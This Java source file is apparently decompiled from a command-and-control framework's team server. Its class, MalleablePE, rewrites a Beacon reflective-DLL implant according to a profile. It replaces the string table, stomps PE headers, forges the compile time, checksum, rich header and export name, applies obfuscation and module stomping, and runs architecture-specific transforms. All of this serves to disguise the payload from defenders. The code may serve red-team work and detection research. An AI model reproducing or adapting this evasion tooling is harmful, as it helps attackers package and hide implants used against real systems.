package pe;

import aggressor.TeamServerProps;
import c2profile.Profile;
import c2profile.Program;
import c2profile.SmartBuffer;
import common.CommonUtils;
import common.ReflectiveDLL;
import common.ReflectiveLoaderInfo;

import java.util.Arrays;
import java.util.Iterator;

public class MalleablePE {
    Profile profile;

    public MalleablePE(Profile profile) {
        this.profile = profile;
    }

    public byte[] strings(byte[] var1) {
        String var2 = CommonUtils.bString(var1);
        int var3 = var2.indexOf("TTTTSSSSUUUUVVVVWWWWXXXXYYYYZZZZ");
        if (var3 == -1) {
            CommonUtils.print_error("new string table not found (MalleablePE)");
            return var1;
        } else {
            SmartBuffer var4 = this.profile.getToString(".stage").copy();
            Iterator var5 = var4.iterator();
            while (var5.hasNext()) {
                String var6 = CommonUtils.bString((byte[]) var5.next()).trim();
                if (CommonUtils.isin(var6, var2)) {
                    var5.remove();
                }
            }

            byte[] var8 = CommonUtils.padg(var4.getBytes(), 4096);
            if (var8.length > 4096) {
                int var7 = var8.length;
                var8 = Arrays.copyOfRange(var8, 0, 4096);
                CommonUtils.print_warn("Truncated PE strings table to " + var8.length + " bytes from " + var7 + " bytes");
            }

            var2 = CommonUtils.replaceAt(var2, CommonUtils.bString(var8), var3);
            return CommonUtils.toBytes(var2);
        }
    }

    public byte[] process(byte[] pe, String arch) {
        PEParser peParser = PEParser.load(pe);
        ReflectiveLoaderInfo reflectiveLoaderInfo = ReflectiveDLL.getReflectiveLoaderInfo(peParser, pe);
        pe = this.pre_process(pe, arch);
        return this.post_process(pe, arch, reflectiveLoaderInfo);
    }

    public byte[] pre_process(byte[] pe, String arch) {
        pe = this.strings(pe);
        boolean useRWX = this.profile.option(".stage.userwx");
        int imageSize = this.profile.getInt(".stage.image_size_" + arch);
        String compileTime = this.profile.getString(".stage.compile_time");
        boolean obfuscate = this.profile.option(".stage.obfuscate");
        String name = this.profile.getString(".stage.name");
        int checksum = this.profile.getInt(".stage.checksum");
        String module = this.profile.getString(".stage.module_" + arch);
        boolean stompPE = this.profile.option(".stage.stomppe");
        String richHeader = this.profile.getString(".stage.rich_header");
        int entrypoint = this.profile.getInt(".stage.entry_point");

        PEEditor peEditor = new PEEditor(pe);
        if ("true".equalsIgnoreCase(TeamServerProps.getPropsFile().getString("logging.PEEditor_MalleablePE", "false"))) {
            peEditor.setLogActions(true);
        }

        peEditor.checkAssertions();
        if (!"<DEFAULT>".equals(richHeader)) {
            peEditor.insertRichHeader(CommonUtils.toBytes(richHeader));
        }

        if (stompPE) {
            peEditor.stompPE();
        }

        if (useRWX) {
            peEditor.setRWXHint(useRWX);
        }

        if (!compileTime.equals("")) {
            peEditor.setCompileTime(compileTime);
        }

        if (imageSize > 0) {
            peEditor.setImageSize(imageSize);
        }

        if (checksum > 0) {
            peEditor.setChecksum(checksum);
        }

        if (!name.equals("")) {
            peEditor.setExportName(name);
        }

        if (entrypoint >= 0) {
            peEditor.setEntryPoint(entrypoint);
        }

        peEditor.obfuscate(obfuscate);
        if (!module.equals("")) {
            peEditor.setModuleStomp(module);
        }

        return peEditor.getImage();
    }

    public byte[] post_process(byte[] pe, String arch, ReflectiveLoaderInfo reflectiveLoaderInfo) {
        byte[] var4 = (new BeaconRDLL(this.profile, arch)).process(pe, reflectiveLoaderInfo);
        String fileName;
        if ("x86".equals(arch)) {
            fileName = ".stage.transform-x86";
        } else if ("x64".equals(arch)) {
            fileName = ".stage.transform-x64";
        } else {
            fileName = "";
            var4 = new byte[0];
        }

        Program program = this.profile.getProgram(fileName);
        return program == null ? var4 : program.transformData(var4);
    }
}
